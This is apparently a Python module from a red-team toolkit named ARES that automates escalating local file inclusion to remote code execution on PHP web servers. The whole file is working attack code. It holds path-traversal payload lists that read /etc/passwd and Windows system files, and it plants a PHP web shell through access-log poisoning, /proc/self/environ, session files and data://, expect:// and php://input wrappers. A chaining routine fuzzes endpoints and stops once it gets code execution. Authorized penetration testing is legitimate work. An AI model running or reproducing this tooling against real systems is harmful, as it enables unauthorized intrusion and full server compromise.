"""ARES Red Team - LFI to RCE Escalation
Chains Local File Inclusion into Remote Code Execution via:
- Log poisoning (Apache/Nginx access logs)
- /proc/self/environ injection
- PHP session file injection
- PHP filter chains
- Wrapper exploitation (expect://, data://, input://)
For authorized penetration testing exercises only.
"""

from __future__ import annotations
import asyncio
import base64
import urllib.parse
from dataclasses import dataclass, field
from typing import Optional

from tools.red.web_exploit import _http_request


@dataclass
class LFItoRCEResult:
    rce_achieved: bool = False
    method: str = ""
    lfi_param: str = ""
    endpoint: str = ""
    evidence: str = ""
    exec_url: str = ""

    def to_dict(self):
        return {k: v for k, v in self.__dict__.items() if v}


# Common LFI paths to test
LFI_PATHS = [
    # Linux
    ("../../../etc/passwd", "root:"),
    ("....//....//....//etc/passwd", "root:"),
    ("..%2f..%2f..%2fetc%2fpasswd", "root:"),
    ("/etc/passwd", "root:"),
    ("....\\....\\....\\etc\\passwd", "root:"),
    # Null byte (old PHP)
    ("../../../etc/passwd%00", "root:"),
    ("../../../etc/passwd%00.jpg", "root:"),
    # Double encoding
    ("..%252f..%252f..%252fetc%252fpasswd", "root:"),
    # Windows
    ("..\\..\\..\\windows\\win.ini", "[extensions]"),
    ("..\\..\\..\\windows\\system32\\drivers\\etc\\hosts", "localhost"),
]

# Log files to read for log poisoning
LOG_FILES = [
    "/var/log/apache2/access.log",
    "/var/log/apache/access.log",
    "/var/log/apache2/error.log",
    "/var/log/httpd/access_log",
    "/var/log/httpd/error_log",
    "/var/log/nginx/access.log",
    "/var/log/nginx/error.log",
    "/var/log/auth.log",
    "/var/log/syslog",
    "/proc/self/environ",
    "/proc/self/fd/0",
    "/proc/self/fd/1",
    "/proc/self/fd/2",
]

# PHP wrapper techniques
PHP_WRAPPERS = [
    # data:// wrapper
    ("data://text/plain;base64,{b64}", "data:// wrapper"),
    # expect:// wrapper
    ("expect://{cmd}", "expect:// wrapper"),
    # input:// wrapper (POST body becomes code)
    ("php://input", "php://input wrapper"),
    # filter chain for arbitrary write
    ("php://filter/convert.base64-encode/resource=/etc/passwd", "php://filter"),
]

# Common LFI params
LFI_PARAMS = [
    "file", "path", "page", "include", "doc", "document", "template",
    "folder", "root", "dir", "pg", "style", "pdf", "lang", "view",
    "content", "layout", "mod", "conf", "type", "name",
]


async def detect_lfi(target: str, port: int, path: str, param: str,
                      use_tls: bool = False) -> Optional[str]:
    """Detect LFI on a parameter. Returns the working traversal payload or None."""
    for payload, indicator in LFI_PATHS:
        encoded = urllib.parse.quote(payload)
        test_path = f"{path}?{param}={encoded}"
        status, body, _ = await _http_request(target, port, test_path, use_tls=use_tls)
        if status == 200 and indicator in body:
            return payload
    return None


async def lfi_to_rce_log_poison(target: str, port: int, path: str, param: str,
                                  lfi_payload: str, use_tls: bool = False) -> Optional[LFItoRCEResult]:
    """Attempt RCE via log poisoning: inject PHP code in User-Agent, then include log file."""
    result = LFItoRCEResult(lfi_param=param, endpoint=path)

    # Step 1: Inject PHP code in User-Agent header (gets written to access log)
    php_payload = '<?php system($_GET["c"]); ?>'
    await _http_request(target, port, "/ARES_LOG_POISON", use_tls=use_tls,
                        headers={"User-Agent": php_payload})

    # Step 2: Include the log file via LFI
    for log_file in LOG_FILES:
        traversal_depth = lfi_payload.count("../")
        traversal = "../" * max(traversal_depth, 5)
        log_path = traversal + log_file.lstrip("/")
        encoded = urllib.parse.quote(log_path)
        test_path = f"{path}?{param}={encoded}&c=id"
        status, body, _ = await _http_request(target, port, test_path, use_tls=use_tls)

        if status == 200 and "uid=" in body:
            result.rce_achieved = True
            result.method = f"Log poisoning via {log_file}"
            result.evidence = body[:200]
            result.exec_url = test_path
            return result

    return None


async def lfi_to_rce_proc_environ(target: str, port: int, path: str, param: str,
                                    lfi_payload: str, use_tls: bool = False) -> Optional[LFItoRCEResult]:
    """RCE via /proc/self/environ - inject code in HTTP headers read from environ."""
    result = LFItoRCEResult(lfi_param=param, endpoint=path)

    traversal_depth = lfi_payload.count("../")
    traversal = "../" * max(traversal_depth, 5)
    environ_path = traversal + "proc/self/environ"
    encoded = urllib.parse.quote(environ_path)

    # Inject PHP code in User-Agent, then read /proc/self/environ
    php_payload = '<?php system($_GET["c"]); ?>'
    test_path = f"{path}?{param}={encoded}&c=id"
    status, body, _ = await _http_request(target, port, test_path, use_tls=use_tls,
                                           headers={"User-Agent": php_payload})

    if status == 200 and "uid=" in body:
        result.rce_achieved = True
        result.method = "/proc/self/environ injection"
        result.evidence = body[:200]
        result.exec_url = test_path
        return result

    return None


async def lfi_to_rce_php_wrappers(target: str, port: int, path: str, param: str,
                                    use_tls: bool = False) -> Optional[LFItoRCEResult]:
    """RCE via PHP wrappers (data://, expect://, php://input)."""
    result = LFItoRCEResult(lfi_param=param, endpoint=path)

    # data:// wrapper
    php_code = '<?php system($_GET["c"]); ?>'
    b64_code = base64.b64encode(php_code.encode()).decode()
    data_url = f"data://text/plain;base64,{b64_code}"
    encoded = urllib.parse.quote(data_url)
    test_path = f"{path}?{param}={encoded}&c=id"
    status, body, _ = await _http_request(target, port, test_path, use_tls=use_tls)
    if status == 200 and "uid=" in body:
        result.rce_achieved = True
        result.method = "data:// wrapper"
        result.evidence = body[:200]
        result.exec_url = test_path
        return result

    # expect:// wrapper
    expect_url = "expect://id"
    encoded = urllib.parse.quote(expect_url)
    test_path = f"{path}?{param}={encoded}"
    status, body, _ = await _http_request(target, port, test_path, use_tls=use_tls)
    if status == 200 and "uid=" in body:
        result.rce_achieved = True
        result.method = "expect:// wrapper"
        result.evidence = body[:200]
        result.exec_url = test_path
        return result

    # php://input wrapper (send code in POST body)
    input_url = "php://input"
    encoded = urllib.parse.quote(input_url)
    test_path = f"{path}?{param}={encoded}"
    status, body, _ = await _http_request(target, port, test_path, method="POST",
                                           body='<?php system("id"); ?>', use_tls=use_tls)
    if status == 200 and "uid=" in body:
        result.rce_achieved = True
        result.method = "php://input wrapper"
        result.evidence = body[:200]
        result.exec_url = test_path
        return result

    return None


async def lfi_to_rce_session(target: str, port: int, path: str, param: str,
                               lfi_payload: str, use_tls: bool = False) -> Optional[LFItoRCEResult]:
    """RCE via PHP session file injection."""
    result = LFItoRCEResult(lfi_param=param, endpoint=path)

    # Step 1: Create a session with PHP code in a session variable
    php_code = '<?php system($_GET["c"]); ?>'
    session_name = "ARES_SESS"

    # Try to inject via login/register form
    status, _, headers = await _http_request(target, port, path, use_tls=use_tls,
                                              headers={"Cookie": f"PHPSESSID={session_name}"})
    # Inject code via a parameter that gets stored in session
    for inject_param in ["username", "name", "user", "search", "q"]:
        await _http_request(target, port, f"{path}?{inject_param}={urllib.parse.quote(php_code)}",
                           use_tls=use_tls,
                           headers={"Cookie": f"PHPSESSID={session_name}"})

    # Step 2: Include the session file
    session_paths = [
        f"/tmp/sess_{session_name}",
        f"/var/lib/php/sessions/sess_{session_name}",
        f"/var/lib/php5/sess_{session_name}",
        f"/tmp/php_sessions/sess_{session_name}",
    ]

    traversal_depth = lfi_payload.count("../")
    traversal = "../" * max(traversal_depth, 5)

    for sess_path in session_paths:
        inc_path = traversal + sess_path.lstrip("/")
        encoded = urllib.parse.quote(inc_path)
        test_path = f"{path}?{param}={encoded}&c=id"
        status, body, _ = await _http_request(target, port, test_path, use_tls=use_tls,
                                               headers={"Cookie": f"PHPSESSID={session_name}"})
        if status == 200 and "uid=" in body:
            result.rce_achieved = True
            result.method = f"PHP session injection via {sess_path}"
            result.evidence = body[:200]
            result.exec_url = test_path
            return result

    return None


async def full_lfi_to_rce(target: str, port: int = 80,
                           use_tls: bool = False) -> list[LFItoRCEResult]:
    """Full LFI to RCE attack chain."""
    results = []

    # Discover LFI-vulnerable endpoints
    from tools.red.web_exploit import fuzz_endpoints
    endpoints = await fuzz_endpoints(target, port, use_tls, concurrency=50)

    # Test each endpoint for LFI
    for ep in endpoints:
        if ep.status_code != 200:
            continue
        parsed = urllib.parse.urlparse(ep.url)
        ep_path = parsed.path

        for param in LFI_PARAMS:
            lfi_payload = await detect_lfi(target, port, ep_path, param, use_tls)
            if not lfi_payload:
                continue

            # Try all LFI->RCE chains
            chains = [
                lfi_to_rce_php_wrappers(target, port, ep_path, param, use_tls),
                lfi_to_rce_log_poison(target, port, ep_path, param, lfi_payload, use_tls),
                lfi_to_rce_proc_environ(target, port, ep_path, param, lfi_payload, use_tls),
                lfi_to_rce_session(target, port, ep_path, param, lfi_payload, use_tls),
            ]

            for chain in chains:
                r = await chain
                if r and r.rce_achieved:
                    results.append(r)
                    return results  # Got RCE

    return results
